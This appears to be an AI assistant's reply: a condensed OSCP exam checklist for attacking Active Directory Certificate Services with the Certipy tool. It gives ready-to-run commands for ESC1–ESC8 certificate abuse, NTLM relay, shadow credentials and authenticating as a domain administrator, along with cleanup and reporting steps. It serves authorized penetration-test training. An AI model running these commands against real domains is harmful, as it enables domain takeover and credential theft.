Here is your **AD CS / Certipy Master Checklist**, completely restructured into your preferred **OSCP MASTER CHECKLIST** format. It is heavily condensed, highly scannable, and optimized for quick lookup during an engagement or exam.

---

# 🛡️ OSCP MASTER CHECKLIST: AD CS & Certipy

> [!TLDR]
> **Core Workflow:** `Find → Identify Path → Verify Permissions → Request → Auth → Validate → Cleanup`
> **Core Modules:** `find` | `req` | `auth` | `shadow` | `template` | `ca` | `account` | `cert` | `relay` | `parse` | `forge`
> **Golden Rule:** A template is only vulnerable if: **(1)** You can enroll, **(2)** It permits authentication, **(3)** You can control the identity (SAN/UPN/SID), and **(4)** It maps to a privileged account.

> [!QUESTION]
> **The 5 Core AD CS Questions:**
> 1. **Who can enroll?** (User, Authenticated Users, Everyone?)
> 2. **What can they request?** (User, Machine, Enrollment Agent?)
> 3. **Who controls the identity?** (Subject, UPN, SAN, SID?)
> 4. **Can it authenticate?** (Client Auth, Smart Card, PKINIT, Any Purpose?)
> 5. **What identity does it give me?** (Current user, Admin, DC?)

---

## 🎯 Mission Control: Authentication & Connection
> [!CHECK] Always verify your authentication method before running modules.

- [ ] **Password Auth:** `certipy find -u 'user@domain.local' -p 'Password123!' -dc-ip 10.10.10.10`
- [ ] **NTLM Auth:** `certipy find -u 'user@domain.local' -hashes ':NTHASH' -dc-ip 10.10.10.10`
- [ ] **Kerberos Auth:** `export KRB5CCNAME=user.ccache` → `certipy find -k -dc-ip 10.10.10.10`

> [!WARNING]
> Kerberos operations strictly require correct DNS resolution, valid SPNs, and synchronized time. If Kerberos fails, fall back to NTLM or Password auth with `-dc-ip`.

---

## 🔍 Enumeration: Discovery & Analysis
> [!CHECK] Run these in order to map the attack surface.

- [ ] **Baseline Discovery:**
  > [!EXAMPLE]
  > `certipy find -u 'user@domain' -p 'Password123!' -dc-ip 10.10.10.10 -text -stdout`
- [ ] **Vulnerability Filtering (Fast Path):**
  > [!EXAMPLE]
  > `certipy find -u 'user@domain' -p 'Password123!' -dc-ip 10.10.10.10 -vulnerable -text -stdout`
- [ ] **Save Evidence:**
  > [!EXAMPLE]
  > `certipy find -u 'user@domain' -p 'Password123!' -dc-ip 10.10.10.10 -vulnerable -output adcs_findings`
- [ ] **Offline Analysis (if you have registry dump):**
  > [!EXAMPLE]
  > `certipy parse adcs.reg -vulnerable -text -stdout`

---

## 🚀 PrivEsc: ESC Attack Primitives
> [!ATTENTION] Do not memorize ESC numbers. Memorize the **primitives** below.

### 🔴 ESC1: Enrollee-Supplied Subject/SAN
> [!CHECK] Template allows requester to define UPN/SAN + has Client Authentication EKU.
> [!EXAMPLE]
> `certipy req -u 'user@domain' -p 'Password123!' -ca 'DOMAIN-CA' -template 'VulnTemplate' -upn 'administrator@domain.local' -dc-ip 10.10.10.10 -out esc1_admin`

### 🔴 ESC3: Enrollment Agent
> [!CHECK] You have a valid Certificate Request Agent (CRA) PFX + target template allows on-behalf-of.
> [!EXAMPLE]
> `certipy req -u 'agent@domain' -p 'Password123!' -ca 'DOMAIN-CA' -template 'User' -on-behalf-of 'DOMAIN\Administrator' -pfx agent.pfx -dc-ip 10.10.10.10 -out esc3_admin`

### 🔴 ESC4: Template ACL Abuse
> [!CHECK] You have `WriteProperty` or `GenericAll` on the template object.
> [!DANGER] Always backup before modifying.
> [!EXAMPLE]
> 1. `certipy template -template 'VulnTemplate' -save-configuration esc4_backup.json`
> 2. *(Modify template to be ESC1 vulnerable via bloodyAD/impacket or Certipy)*
> 3. `certipy template -template 'VulnTemplate' -write-configuration esc4_backup.json` *(Cleanup)*

### 🔴 ESC6: EDITF_ATTRIBUTESUBJECTALTNAME2
> [!CHECK] CA-level setting allows SAN injection regardless of template restrictions.
> [!EXAMPLE]
> `certipy req -u 'user@domain' -p 'Password123!' -ca 'DOMAIN-CA' -template 'User' -upn 'administrator@domain.local' -dc-ip 10.10.10.10 -out esc6_admin`

### 🔴 ESC8: NTLM Relay to AD CS
> [!CHECK] Web Enrollment is enabled and accessible, and you can relay a victim's NTLM auth to it.
> [!DANGER] Active, noisy operation. Authorized labs only.
> [!EXAMPLE]
> `certipy relay -target 'http://10.10.10.20' -ca 'DOMAIN-CA' -template 'VulnTemplate'`

### 🔴 ESC9/10: Weak Certificate Mapping
> [!CHECK] Domain maps certificates to accounts via weak UPN/SID matching. Test by requesting a cert for an account you control, then modifying its UPN/SID to match a target.

### 🔴 Shadow Credentials (Key Credential Link)
> [!CHECK] You have `GenericWrite` or `WriteProperty` on `msDS-KeyCredentialLink` of a target.
> [!EXAMPLE]
> 1. `certipy shadow add -account 'target_user' -u 'user@domain' -p 'Password123!' -dc-ip 10.10.10.10` *(Note the Device ID)*
> 2. `certipy auth -pfx target_user.pfx -dc-ip 10.10.10.10`
> 3. `certipy shadow remove -account 'target_user' -device-id 'GUID_FROM_STEP_1' -u 'user@domain' -p 'Password123!'`

---

## 🏛️ Active Directory: CA & Account Management
> [!CHECK] Use these when you have elevated CA or Directory permissions.

- [ ] **List CA Templates:**
  > [!EXAMPLE] `certipy ca -u 'user@domain' -p 'Password123!' -ca 'DOMAIN-CA' -list-templates -dc-ip 10.10.10.10`
- [ ] **Create Computer Account (for RBCD/Shadow Credentials):**
  > [!EXAMPLE] `certipy account create -user 'ATTACKER$' -pass 'Password123!' -u 'user@domain' -p 'Password123!' -dc-ip 10.10.10.10`
- [ ] **Update Account SPN/UPN:**
  > [!EXAMPLE] `certipy account update -user 'ATTACKER$' -upn 'administrator@domain.local' -u 'user@domain' -p 'Password123!' -dc-ip 10.10.10.10`

---

## 🔄 Pivoting & Post-Exploitation: Auth & Cert Manipulation
> [!CHECK] You have a `.pfx` file. Now what?

- [ ] **Basic Authentication (Get TGT/NT Hash):**
  > [!EXAMPLE] `certipy auth -pfx admin.pfx -dc-ip 10.10.10.10`
- [ ] **Save Kerberos Ticket (.kirbi):**
  > [!EXAMPLE] `certipy auth -pfx admin.pfx -kirbi -dc-ip 10.10.10.10`
- [ ] **Open LDAP Shell (Schannel):**
  > [!EXAMPLE] `certipy auth -pfx admin.pfx -ldap-shell -dc-ip 10.10.10.10`
- [ ] **Extract Private Key from PFX:**
  > [!EXAMPLE] `certipy cert -pfx admin.pfx -nocert -out admin.key`
- [ ] **Combine Cert + Key into new PFX:**
  > [!EXAMPLE] `certipy cert -key admin.key -cert admin.crt -export -out admin_new.pfx`

---

## 📸 Proof Collection
> [!CHECK] Document these exact fields for your report/evidence.

- [ ] **CA Name & Host**
- [ ] **Vulnerable Template Name**
- [ ] **Enrollment Principal** (Who can enroll?)
- [ ] **Vulnerable Property** (e.g., `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`)
- [ ] **EKU** (e.g., `Client Authentication`)
- [ ] **Certificate Identity Requested** (e.g., `administrator@domain.local`)
- [ ] **Request ID / Serial Number** (from `certipy req` output)
- [ ] **Authentication Result** (Screenshot of `certipy auth` showing NT Hash / TGT / LDAP access)

---

## ⚠️ Final Exam Check: Troubleshooting & Cleanup

### 🛠️ Troubleshooting Matrix
| Error / Symptom | Likely Cause | Quick Fix |
| :--- | :--- | :--- |
| `CERTSRV_E_TEMPLATE_DENIED` | No enrollment rights or template not published. | Check `certipy find` output. Verify CA name is exact. |
| `KDC_ERR_CLIENT_NAME_MISMATCH` | Cert UPN/SID doesn't match target account. | Verify `-upn` or `-sid` flag matches the target exactly. |
| Auth succeeds, but no access | Weak mapping or wrong EKU. | Check if template actually has `Client Authentication` or `PKINIT` EKU. |
| Kerberos fails globally | Time sync or DNS issue. | Run: `timedatectl`, `nslookup dc.domain.local`, check `$KRB5CCNAME`. |

### 🧹 Cleanup Checklist
> [!DANGER] Leaving artifacts behind is a critical failure in professional engagements.

- [ ] **Restore Template Config:** `certipy template -template 'Name' -write-configuration backup.json`
- [ ] **Remove Shadow Credential:** `certipy shadow remove -account 'target' -device-id 'GUID'`
- [ ] **Delete Test Accounts:** `certipy account delete -user 'ATTACKER$' -u 'user@domain' -p 'Password123!'`
- [ ] **Secure Local Artifacts:** `shred -u *.pfx *.key *.ccache` (or move to secure evidence vault).

---

> [!SUCCESS]
> **Exam Mindset:** Don't start with the exploit. Start with the trust relationship. 
> `Permission → Certificate → Identity → Authentication → Privilege`. If you can trace that chain, you own the domain.